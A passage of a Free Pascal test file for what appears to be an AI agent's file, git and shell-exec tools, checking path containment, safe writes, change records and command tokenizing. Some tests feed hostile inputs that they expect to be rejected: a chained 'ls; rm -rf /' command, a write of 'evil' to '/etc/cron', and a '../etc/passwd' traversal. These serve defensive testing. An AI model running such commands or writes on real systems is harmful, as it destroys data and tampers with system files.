  '/' 根仅自等；IsPathSafe 空入参 fail-closed，比单源更严，同样拒绝）。 }
procedure TestIsPathSafeDegenerateRoots;
begin
  CheckFalse(IsPathSafe('', ''), 'empty root denies even empty path');
  CheckFalse(IsPathSafe('', '/tmp/x'), 'empty root denies absolute');
  CheckFalse(IsPathSafe('/tmp', ''), 'empty path denied');
  CheckTrue(IsPathSafe('/', '/'), 'slash root self-equal');
  CheckFalse(IsPathSafe('/', '/etc'), 'slash root rejects non-self');
  CheckFalse(IsPathSafe('/tmp/repo', '/tmp/repo-evil/f'), 'sibling prefix denied');
  CheckTrue(IsPathSafe('/tmp', '/tmp/probe-nonexistent-xyz/f'), 'child allowed');
  CheckFalse(IsPathSafe('/tmp/repo', '../etc/passwd'), 'dotdot denied');
end;

{ ── ListDir 测试 ────────────────────────────────────────────────────────── }

procedure TestListDirOk;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir: string;
  Ok: Boolean;
  Data: IJsonDocument;
  Arr: TJsonValue;
  N: UInt32;
begin
  TmpDir := MakeTmpDir;
  try
    WriteFileText(PathJoinN([TmpDir, 'a.txt']), 'a', PermDefault);
    WriteFileText(PathJoinN([TmpDir, 'b.txt']), 'b', PermDefault);
    Ctx.LogicalRoot := TmpDir;

    TryJsonParse('{}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolListDir(Ctx, Input, Result);
    CheckTrue(Ok, 'listdir ok');
    CheckTrue(Result.Ok, 'result ok');

    TryJsonParse(string(Result.Output), Data);
    CheckTrue(Assigned(Data), 'output parse ok');
    Arr := Data.Root;
    CheckTrue(Arr.IsArray, 'is array');
    N := Arr.ArrayLen;
    CheckTrue(N >= 2, 'at least 2 entries');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ ── GitStatus 测试 ──────────────────────────────────────────────────────── }

procedure TestGitStatusNoRepo;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolGitStatus(Ctx, Input, Result);
  CheckFalse(Ok, 'no repo fails');
  CheckFalse(Result.Ok, 'result not ok');
  CheckTrue(Pos('git repository', Result.Error) > 0, 'error mentions git');
end;

{ ── GitDiff 测试 ────────────────────────────────────────────────────────── }

procedure TestGitDiffNoRepo;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolGitDiff(Ctx, Input, Result);
  CheckFalse(Ok, 'no repo fails');
  CheckFalse(Result.Ok, 'result not ok');
  CheckTrue(Pos('git repository', Result.Error) > 0, 'error mentions git');
end;

{ R819：git no-repo 文面单源（status + diff 两入口真路同词；错误面包前后缀含入断言） }
procedure TestGitNoRepoTextSingleSource;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  Ok: Boolean;
begin
  CheckEqual('no git repository attached (root=', kGitNoRepoPrefix, 'const single-source');
  CheckEqual('no git repository attached (root=/w)', GitNoRepoText('/w'), 'pure single-source');
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolGitStatus(Ctx, Input, Res);
  CheckFalse(Ok, 'status leg refused');
  CheckTrue(Pos(GitNoRepoText('/tmp'), Res.Error) > 0, 'status leg single-source');
  Ok := ToolGitDiff(Ctx, Input, Res);
  CheckFalse(Ok, 'diff leg refused');
  CheckTrue(Pos(GitNoRepoText('/tmp'), Res.Error) > 0, 'diff leg single-source');
end;

{ T4 等价门测其一：状态串新旧对照 —— 工具别名 8 串须与 workspace 真源逐字同序
  （序数透明；漂移即 check-duplication 规则 11 红的前置语义断言）。 }
procedure TestT4ToolGitStatusKindEquivalence;
var
  K: Integer;
begin
  for K := 0 to 7 do
    CheckEqual(GitStatusKindToStr(TGitStatusKind(K)),
      ToolGitStatusKindToStr(TToolGitStatusKind(K)), 'kind ' + IntToStr(K));
end;

{ T4 等价门测其二：hunk 六字段新旧对照 + JSON 形状冻结。
  Fake 仓经端口供给（不直连 workspace/core，不改 JSON 形状）。 }
type
  TT4FakeGitRepo = class(TInterfacedObject, IToolGitRepository)
  public
    function Status: TToolGitStatusEntries;
    function Diff(const ARef: string): TToolGitDiff;
  end;

function TT4FakeGitRepo.Status: TToolGitStatusEntries;
begin
  Result := nil;
end;

function TT4FakeGitRepo.Diff(const ARef: string): TToolGitDiff;
begin
  Result := Default(TToolGitDiff);
  SetLength(Result.Hunks, 1);
  Result.Hunks[0].OldStart := 1;
  Result.Hunks[0].OldCount := 3;
  Result.Hunks[0].NewStart := 1;
  Result.Hunks[0].NewCount := 4;
  Result.Hunks[0].Header := '@@ -1,3 +1,4 @@';
  SetLength(Result.Hunks[0].Lines, 2);
  Result.Hunks[0].Lines[0] := ' context';
  Result.Hunks[0].Lines[1] := '+added';
end;

procedure TestT4ToolGitDiffHunkEquivalence;
var
  ToolHunk: TToolGitDiffHunk;
  WsHunk: TGitDiffHunk;
  Ctx: TToolContext;
  Repo: IToolGitRepository;
  Input: TJsonValue;
  Doc, OutDoc: IJsonDocument;
  Res: TToolResult;
  Arr, Hunk, Lines: TJsonValue;
begin
  { 记录六字段新旧对照 }
  ToolHunk := Default(TToolGitDiffHunk);
  ToolHunk.OldStart := 1;
  ToolHunk.OldCount := 3;
  ToolHunk.NewStart := 1;
  ToolHunk.NewCount := 4;
  ToolHunk.Header := '@@ -1,3 +1,4 @@';
  SetLength(ToolHunk.Lines, 2);
  ToolHunk.Lines[0] := ' context';
  ToolHunk.Lines[1] := '+added';
  WsHunk := Default(TGitDiffHunk);
  WsHunk.OldStart := 1;
  WsHunk.OldCount := 3;
  WsHunk.NewStart := 1;
  WsHunk.NewCount := 4;
  WsHunk.Header := '@@ -1,3 +1,4 @@';
  SetLength(WsHunk.Lines, 2);
  WsHunk.Lines[0] := ' context';
  WsHunk.Lines[1] := '+added';
  CheckEqual(Int64(WsHunk.OldStart), Int64(ToolHunk.OldStart), 'old_start');
  CheckEqual(Int64(WsHunk.OldCount), Int64(ToolHunk.OldCount), 'old_count');
  CheckEqual(Int64(WsHunk.NewStart), Int64(ToolHunk.NewStart), 'new_start');
  CheckEqual(Int64(WsHunk.NewCount), Int64(ToolHunk.NewCount), 'new_count');
  CheckEqual(WsHunk.Header, ToolHunk.Header, 'header');
  CheckEqual(Int64(Length(WsHunk.Lines)), Int64(Length(ToolHunk.Lines)), 'lines len');
  { JSON 形状冻结：经 Fake 仓走 ToolGitDiff，hunk 六键齐全且值正确 }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Repo := TT4FakeGitRepo.Create;
  Ctx.GitRepo := Repo;
  try
    TryJsonParse('{}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    CheckTrue(ToolGitDiff(Ctx, Input, Res), 'diff ok');
    CheckTrue(Res.Ok, 'result ok');
    TryJsonParse(string(Res.Output), OutDoc);
    CheckTrue(Assigned(OutDoc), 'output parses');
    Arr := OutDoc.Root;
    CheckTrue(Arr.IsArray, 'is array');
    CheckEqual(Int64(1), Int64(Arr.ArrayLen), 'one hunk');
    Hunk := Arr.ArrayGet(0);
    CheckTrue(Hunk.IsObject, 'hunk object');
    CheckEqual(Int64(1), Hunk.ObjectGet('old_start').AsInt, 'old_start json');
    CheckEqual(Int64(3), Hunk.ObjectGet('old_count').AsInt, 'old_count json');
    CheckEqual(Int64(1), Hunk.ObjectGet('new_start').AsInt, 'new_start json');
    CheckEqual(Int64(4), Hunk.ObjectGet('new_count').AsInt, 'new_count json');
    CheckEqual('@@ -1,3 +1,4 @@', Hunk.ObjectGet('header').AsStr.ToString, 'header json');
    Lines := Hunk.ObjectGet('lines');
    CheckTrue(Lines.IsArray, 'lines array');
    CheckEqual(Int64(2), Int64(Lines.ArrayLen), 'two lines');
    CheckEqual(' context', Lines.ArrayGet(0).AsStr.ToString, 'line0');
    CheckEqual('+added', Lines.ArrayGet(1).AsStr.ToString, 'line1');
  finally
    Ctx.GitRepo := nil;
    Repo := nil;
  end;
end;

{ ── WriteFile 测试 ──────────────────────────────────────────────────────── }

procedure TestWriteFileOk;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
  Content: string;
begin
  TmpDir := MakeTmpDir;
  try
    Ctx.LogicalRoot := TmpDir;
    FilePath := PathJoinN([TmpDir, 'sub', 'new.txt']);
    TryJsonParse('{"path":"sub/new.txt","content":"hello write"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Result);
    CheckTrue(Ok, 'write ok');
    CheckTrue(Result.Ok, 'result ok');
    CheckTrue(Exists(FilePath), 'file exists');
    Content := ReadFileText(FilePath);
    CheckEqual('hello write', Content, 'content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ R186：写前空间门纯函数（未知 -1 放行；不够时 need/available 具名）。 }
procedure TestWriteSpaceRefusalPure;
var
  R: string;
begin
  CheckEqual('', FsWriteSpaceRefusal(1000, -1), 'unknown free allows');
  R := FsWriteSpaceRefusal(10000, 5000);
  CheckTrue(Pos('insufficient disk space', R) > 0, 'refuses: ' + R);
  CheckTrue(Pos('need 10000', R) > 0, 'names need');
  CheckTrue(Pos('available 5000', R) > 0, 'names available');
  CheckEqual('', FsWriteSpaceRefusal(1000, 100000), 'enough free allows');
end;

{ R186：写失败（temp 创建 EACCES）后目标文件必须仍是旧内容。 }
procedure TestWriteFailureKeepsOriginal;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, Path: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    Path := PathJoinN([TmpDir, 'target.txt']);
    WriteFileText(Path, 'ORIGINAL', PermDefault);
    Chmod(TmpDir, TFilePermission($16D)); { 0555: temp 写不进去 }
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"target.txt","content":"NEW"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Result);
    CheckFalse(Ok, 'failed write returns false');
    CheckTrue(Pos('write failed', Result.Error) > 0,
      'named write failure: ' + Result.Error);
    CheckEqual('ORIGINAL', ReadFileText(Path), 'original intact after failure');
  finally
    Chmod(TmpDir, PermDirDefault);
    CleanupTmpDir(TmpDir);
  end;
end;

{ R186：符号链接写入落到真实目标，链接本身保留。 }
procedure TestWriteThroughSymlinkKeepsLink;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, RealPath, LinkPath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    RealPath := PathJoinN([TmpDir, 'real.txt']);
    LinkPath := PathJoinN([TmpDir, 'link.txt']);
    WriteFileText(RealPath, 'OLD', PermDefault);
    Symlink(RealPath, LinkPath);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"link.txt","content":"NEW"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Result);
    CheckTrue(Ok, 'write via symlink ok: ' + Result.Error);
    CheckTrue(IsSymlink(LinkPath), 'link stays a symlink');
    CheckEqual('NEW', ReadFileText(RealPath), 'real target updated');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

procedure TestWriteFileEmptyContentOk;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
  Content: string;
begin
  { Audit fix: empty content is valid (only empty path is rejected). }
  TmpDir := MakeTmpDir;
  try
    Ctx.LogicalRoot := TmpDir;
    FilePath := PathJoinN([TmpDir, 'empty.txt']);
    TryJsonParse('{"path":"empty.txt","content":""}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Result);
    CheckTrue(Ok, 'empty content write ok');
    CheckTrue(Result.Ok, 'result ok');
    CheckTrue(Exists(FilePath), 'file exists');
    Content := ReadFileText(FilePath);
    CheckEqual('', Content, 'empty content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

procedure TestWriteFileOutsideRoot;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"/etc/cron","content":"evil"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Result);
    CheckFalse(Ok, 'outside root fails');
    CheckFalse(Result.Ok, 'result not ok');
    CheckTrue(Pos(FsOutsideRootText('/etc/cron'), Result.Error) > 0, 'writefile leg contains single-source');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

function RunWriteFacts(const ARoot, APath, AText: string;
  out AResult: TToolResult): Boolean;
var
  Ctx: TExecCtx;
  B: IJsonBuilder;
  Doc: IJsonDocument;
begin
  Ctx := Default(TExecCtx);
  Ctx.LogicalRoot := ARoot;
  B := JsonBuilder(128);
  B.BeginObject;
  B.Key('path'); B.Str(APath);
  B.Key('content'); B.Str(AText);
  B.EndObject;
  CheckTrue(TryJsonParse(B.ToString, Doc), 'write input parses');
  Result := ToolWriteFile(Ctx, Doc.Root, AResult);
end;

function DecodeFacts(const AResult: TToolResult): TFileChanges;
var
  Err: string;
begin
  CheckTrue(AResult.FileChanges <> '', 'applied facts present');
  CheckTrue(TryFileChangesFromJSON(string(AResult.FileChanges), Result, Err),
    'applied facts valid: ' + Err);
end;

procedure TestWriteFileFactsPerCall;
var
  Root, Path, FirstSnapshot: string;
  R1, R2, R3: TToolResult;
  Facts: TFileChanges;
begin
  Root := MakeTmpDir;
  try
    Path := PathJoin2(Root, 'sub/facts.txt');
    CheckTrue(RunWriteFacts(Root, 'sub/facts.txt', '第一像'#13#10, R1), 'create');
    CheckEqual('第一像'#13#10, ReadFileText(Path), 'created disk bytes');
    Facts := DecodeFacts(R1);
    CheckEqual(1, Length(Facts.Files), 'one applied file');
    CheckEqual('sub/facts.txt', Facts.Files[0].Path, 'display path');
    CheckEqual(Ord(fcaCreate), Ord(Facts.Files[0].Action), 'create action');
    CheckTrue(Facts.Files[0].OldKnown and Facts.Files[0].NewKnown, 'complete create');
    CheckEqual('', Facts.Files[0].OldText, 'create absent before');
    CheckEqual('第一像'#13#10, Facts.Files[0].NewText, 'create after');
    CheckFalse(Facts.Files[0].Truncated, 'complete create not truncated');
    FirstSnapshot := string(R1.FileChanges);
    CheckTrue(RunWriteFacts(Root, 'sub/facts.txt', 'second', R2), 'first overwrite');
    Facts := DecodeFacts(R2);
    CheckEqual(Ord(fcaUpdate), Ord(Facts.Files[0].Action), 'update action');
    CheckEqual('第一像'#13#10, Facts.Files[0].OldText, 'first overwrite owns before');
    CheckEqual('second', Facts.Files[0].NewText, 'first overwrite owns after');
    CheckTrue(RunWriteFacts(Root, 'sub/facts.txt', '', R3), 'second overwrite');
    CheckEqual('', ReadFileText(Path), 'empty disk after second overwrite');
    Facts := DecodeFacts(R3);
    CheckTrue(Facts.Files[0].OldKnown and Facts.Files[0].NewKnown, 'known empty after');
    CheckEqual('second', Facts.Files[0].OldText, 'second overwrite owns before');
    CheckEqual('', Facts.Files[0].NewText, 'second overwrite owns after');
    CheckEqual(FirstSnapshot, string(R1.FileChanges), 'earlier result remains immutable');
    Facts := DecodeFacts(R2);
    CheckEqual('second', Facts.Files[0].NewText, 'earlier update not final disk');
    CheckEqual('written 0 bytes', R3.Text, 'model body preserved');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestWriteFileFactsUnknown;
var
  Root, Path, Text: string;
  R: TToolResult;
  Facts: TFileChanges;
begin
  Root := MakeTmpDir;
  try
    Path := PathJoin2(Root, 'facts.txt');
    Text := StringOfChar('a', kFileChangeTextMaxBytes);
    CheckTrue(RunWriteFacts(Root, 'facts.txt', Text, R), 'exact cap write');
    Facts := DecodeFacts(R);
    CheckTrue(Facts.Files[0].NewKnown, 'exact cap known');
    CheckEqual(Text, Facts.Files[0].NewText, 'exact cap complete');
    Text := Text + 'a';
    CheckTrue(RunWriteFacts(Root, 'facts.txt', Text, R), 'over cap succeeds');
    Facts := DecodeFacts(R);
    CheckTrue(Facts.Files[0].OldKnown, 'old exact cap remains known');
    CheckFalse(Facts.Files[0].NewKnown, 'large new image unknown');
    CheckEqual('', Facts.Files[0].NewText, 'unknown new has no prefix');
    CheckTrue(Facts.Files[0].Truncated, 'over cap marked');
    CheckEqual(Text, ReadFileText(Path), 'large write preserved');
    CheckTrue(RunWriteFacts(Root, 'facts.txt', 'small', R), 'replace large');
    Facts := DecodeFacts(R);
    CheckFalse(Facts.Files[0].OldKnown, 'large before unknown');
    CheckTrue(Facts.Files[0].NewKnown, 'small after known');
    WriteFileText(Path, 'binary'#0'old', PermDefault);
    CheckTrue(RunWriteFacts(Root, 'facts.txt', 'binary'#0'new', R), 'binary write preserved');
    Facts := DecodeFacts(R);
    CheckFalse(Facts.Files[0].OldKnown or Facts.Files[0].NewKnown, 'binary sides unknown');
    CheckEqual('', Facts.Files[0].OldText, 'binary before hidden');
    CheckEqual('', Facts.Files[0].NewText, 'binary after hidden');
    CheckTrue(Facts.Files[0].Truncated, 'binary marked incomplete');
    WriteFileText(Path, #$FF#$FE'bad', PermDefault);
    CheckTrue(RunWriteFacts(Root, 'facts.txt', 'valid', R), 'replace invalid utf8');
    Facts := DecodeFacts(R);
    CheckFalse(Facts.Files[0].OldKnown, 'invalid utf8 before unknown');
    CheckEqual('', Facts.Files[0].OldText, 'invalid utf8 not recoded');
    CheckEqual('valid', Facts.Files[0].NewText, 'valid after');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestWriteFileFactsUnreadable;
var
  Root, Path, Text: string;
  R: TToolResult;
  Facts: TFileChanges;
begin
  Root := MakeTmpDir;
  Path := PathJoin2(Root, 'private.txt');
  try
    WriteFileText(Path, 'private-before', PermDefault);
    Chmod(Path, &200);
    if TryReadFileText(Path, Text) then
      Skip('current user/platform can read a write-only fixture');
    CheckTrue(RunWriteFacts(Root, 'private.txt', 'authorized-after', R), 'write-only replacement succeeds');
    Facts := DecodeFacts(R);
    CheckEqual(Ord(fcaUpdate), Ord(Facts.Files[0].Action), 'unreadable still update');
    CheckFalse(Facts.Files[0].OldKnown, 'unreadable before unknown');
    CheckEqual('', Facts.Files[0].OldText, 'no unreadable content invented');
    CheckTrue(Facts.Files[0].Truncated, 'unreadable incomplete');
    CheckEqual('authorized-after', Facts.Files[0].NewText, 'actual authorized write after');
    Chmod(Path, &600);
    CheckEqual('authorized-after', ReadFileText(Path), 'write-only disk replaced');
  finally
    if FileExists(Path) then Chmod(Path, &600);
    CleanupTmpDir(Root);
  end;
end;

procedure TestWriteFileFactsFailure;
var
  Root: string;
  R: TToolResult;
begin
  Root := MakeTmpDir;
  try
    CheckTrue(RunWriteFacts(Root, 'ok', 'first', R), 'seed nonempty result');
    CheckFalse(RunWriteFacts(Root, '../outside', 'bad', R), 'unsafe rejected');
    CheckEqual('', string(R.FileChanges), 'unsafe has no facts');
    MkdirAll(PathJoin2(Root, 'directory'), PermDirDefault);
    CheckFalse(RunWriteFacts(Root, 'directory', 'bad', R), 'write directory fails');
    CheckEqual('', string(R.FileChanges), 'failed write has no facts');
    CheckEqual('first', ReadFileText(PathJoin2(Root, 'ok')), 'unrelated file unchanged');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ ── Exec 测试 ───────────────────────────────────────────────────────────── }

procedure TestExecChainDenied;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  { 命令链：工具层 fail-closed 防御（裁决层已测；此处测直接调用兜底） }
  TryJsonParse('{"command":"ls; rm -rf /"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckFalse(Ok, 'chain denied');
  CheckFalse(Result.Ok, 'result not ok');
  CheckTrue(Pos('denied', Result.Error) > 0, 'error mentions denied');
end;

{ R226：窄片 AllowExecChain=True 时链经壳执行（权限层已逐段裁决）；
  缺省位仍由 TestExecChainDenied 钉死拒链（关位必红自证）。 }
procedure TestExecChainAllowedWhenFlagSet;
var
  Ctx: TExecCtx;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  Ctx := Default(TExecCtx);
  Ctx.LogicalRoot := '/tmp';
  Ctx.AllowExecChain := True;
  TryJsonParse('{"command":"echo aaa; echo bbb"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckTrue(Ok, 'chain runs when AllowExecChain set');
  CheckTrue(Result.Ok, 'result ok');
  CheckTrue(Pos('aaa', Result.Text) > 0, 'first segment stdout');
  CheckTrue(Pos('bbb', Result.Text) > 0, 'second segment stdout');
  { R226b：换行续接链同判定（权限层换行切段后执行层须同源走壳） }
  Ctx.AllowExecChain := True;
  TryJsonParse('{"command":"echo ccc\necho ddd"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok newline chain');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckTrue(Ok, 'newline chain runs when AllowExecChain set');
  CheckTrue(Pos('ccc', Result.Text) > 0, 'first newline segment stdout');
  CheckTrue(Pos('ddd', Result.Text) > 0, 'second newline segment stdout');
end;

procedure TestExecMissingCommand;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  TryJsonParse('{"command":""}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckFalse(Ok, 'missing command fails');
  CheckTrue(Pos('missing', Result.Error) > 0, 'mentions missing');
end;

procedure TestExecNotFound;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  TryJsonParse('{"command":"code888-definitely-not-a-real-cmd-xyz"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckFalse(Ok, 'not found fails');
  CheckTrue(Pos('not found', Result.Error) > 0, 'mentions not found');
end;

procedure TestExecRunOk;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  { 真执行：echo 走 PATH 解析；引号组为单 token }
  TryJsonParse('{"command":"echo ''hello exec''"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckTrue(Ok, 'exec runs');
  CheckTrue(Result.Ok, 'result ok');
  CheckTrue(Pos('hello exec', Result.Text) > 0, 'stdout captured');
end;

procedure TestExecRunFail;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  TryJsonParse('{"command":"sh -c ''exit 3''"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckFalse(Ok, 'non-zero exit fails');
  CheckTrue(Pos('exit 3', Result.Error) > 0, 'exit code surfaced');
end;

procedure TestExecUnclosedQuote;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  TryJsonParse('{"command":"echo ''unclosed"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  CheckFalse(Ok, 'unclosed quote fails');
  CheckTrue(Pos('invalid', Result.Error) > 0, 'mentions invalid');
end;

{ B121：分词器引号/分隔边（纯函数直测；e2e 只覆单引号组与未闭合拒收，
  双引号组/空引号/token 内引号/制表换行分隔无钉）。 }
procedure CheckTokens(const AInput: string; const AExpected: array of string);
var
  Got: TStringArray;
  I: Integer;
begin
  Got := TokenizeCommandLine(AInput);
  CheckEqual(Length(AExpected), Length(Got), 'token count: ' + AInput);
  for I := 0 to High(AExpected) do
    CheckEqual(AExpected[I], Got[I], 'token[' + IntToStr(I) + ']: ' + AInput);
end;

procedure TestTokenizeQuoteEdges;
begin
  CheckTokens('echo hello', ['echo', 'hello']);
  CheckTokens('  echo   hi  ', ['echo', 'hi']);
  CheckTokens('echo a'#9'b', ['echo', 'a', 'b']);
  CheckTokens('echo a'#10'b', ['echo', 'a', 'b']);
  CheckTokens('echo "hello world"', ['echo', 'hello world']);
  CheckTokens('echo ''hello exec''', ['echo', 'hello exec']);
  CheckTokens('echo ''''', ['echo', '']);
  CheckTokens('echo ""', ['echo', '']);
  CheckTokens('echo a"b c"d', ['echo', 'ab cd']);
  CheckTokens('echo "a"b', ['echo', 'ab']);
  CheckTokens('echo "unclosed', []);
  CheckTokens('echo ''unclosed', []);
  CheckTokens('', []);
  CheckTokens('   ', []);
end;

{ P2-3b 终端会话/游标纯语义：编解码往返 + 窗判定 + 状态机 + 尺寸门。 }
procedure TestTerminalCursorCodec;
var
  C, D: TTerminalCursor;
begin
  C.SessionId := 'tty-7';
  C.Epoch := 3;
  C.Offset := 4096;
  CheckEqual('tty-7:3:4096', TerminalCursorEncode(C), 'wire shape');
  CheckTrue(TerminalCursorDecode('tty-7:3:4096', D), 'decodes');
  CheckEqual('tty-7', D.SessionId, 'session kept');
  CheckEqual(Int64(3), Int64(D.Epoch), 'epoch kept');
  CheckEqual(Int64(4096), Int64(D.Offset), 'offset kept');
  D := TerminalCursorAdvance(C, 100);
  CheckEqual(Int64(4196), Int64(D.Offset), 'advances');
  CheckEqual('tty-7', D.SessionId, 'advance keeps session');
  D := TerminalCursorAdvance(C, High(UInt64));
  CheckEqual(Int64(High(UInt64)), Int64(D.Offset), 'advance saturates');
  CheckFalse(TerminalCursorDecode('', D), 'empty refused');
  CheckFalse(TerminalCursorDecode('no-colons', D), 'bare refused');
  CheckFalse(TerminalCursorDecode(':3:4', D), 'empty session refused');
  CheckFalse(TerminalCursorDecode('s:-1:4', D), 'negative epoch refused');
  CheckFalse(TerminalCursorDecode('s:3:x', D), 'non-numeric offset refused');
end;

procedure TestTerminalReplayWindow;
var
  Start: UInt64;
  Expired: Boolean;
begin
  TerminalReplayWindow(100, 500, 100, Start, Expired);
  CheckFalse(Expired, 'lower bound live');
  CheckEqual(Int64(100), Int64(Start), 'starts at cursor');
  TerminalReplayWindow(100, 500, 300, Start, Expired);
  CheckFalse(Expired, 'mid live');
  CheckEqual(Int64(300), Int64(Start), 'starts mid');
  TerminalReplayWindow(100, 500, 99, Start, Expired);
  CheckTrue(Expired, 'below retained expires');
  CheckEqual(Int64(100), Int64(Start), 'expired restarts at retained');
  TerminalReplayWindow(100, 500, 900, Start, Expired);
  CheckFalse(Expired, 'beyond head not expired');
  CheckEqual(Int64(500), Int64(Start), 'clamped to head');
end;

procedure TestTerminalStateMachine;
var
  S: TTerminalState;
begin
  CheckTrue(TerminalStateIsFinal(tsExited), 'exited final');
  CheckTrue(TerminalStateIsFinal(tsKilled), 'killed final');
  CheckTrue(TerminalStateIsFinal(tsFailed), 'failed final');
  CheckFalse(TerminalStateIsFinal(tsStarting), 'starting live');
  CheckFalse(TerminalStateIsFinal(tsRunning), 'running live');
  S := tsStarting;
  CheckTrue(TerminalStateAdvance(S, tsRunning), 'start runs');
